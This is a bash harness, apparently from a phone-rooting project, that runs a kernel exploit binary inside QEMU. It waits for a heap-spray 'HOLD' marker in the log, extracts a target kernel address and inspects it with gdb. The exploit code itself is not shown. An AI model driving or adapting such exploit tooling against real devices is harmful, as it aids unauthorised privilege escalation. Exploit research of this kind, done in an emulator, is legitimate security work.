#!/bin/bash
set -uo pipefail
cd /home/fangqiyu/projects/mate20-root
NAME="${1:-near-r1}"
LOG="work/logs/$NAME.log"; OUT="work/diag/${NAME}.txt"
GDB="toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-gdb"
pkill -x qemu-system-aarch64 2>/dev/null
for i in $(seq 1 40); do ss -ltn 2>/dev/null | grep -q ':1247 ' || break; sleep 0.5; done
sleep 1; rm -f "$LOG" "$OUT"
QEMU_DEBUG=1 TIMEOUT=1300 bash scripts/run-exploit.sh exploit/build/ghostlock-noshrink-hold "$NAME" 1250 \
    0xffffffc000000000,0xffffffc080000000 >"work/diag/${NAME}-qemu.out" 2>&1 &
QPID=$!
for i in $(seq 1 600); do grep -aq "HOLD after spray" "$LOG" 2>/dev/null && break; sleep 2; done
S=$(grep -a "HOLD after spray" "$LOG" | tail -1 | sed -E 's/.*target=(0x[0-9a-f]+).*/\1/')
{ echo "S=$S"; grep -aE "^\[reclaim\] (DIAG|drain wave|drain fired)" "$LOG" | tail -8; } > "$OUT"
if [ -n "$S" ]; then
  timeout 200 "$GDB" -batch -ex "set pagination off" -ex "set confirm off" \
    -ex "set \$s = $S" -x work/diag/near.gdb >> "$OUT" 2>&1
fi
cat "$OUT"
kill $QPID 2>/dev/null; sleep 1; pkill -x qemu-system-aarch64 2>/dev/null
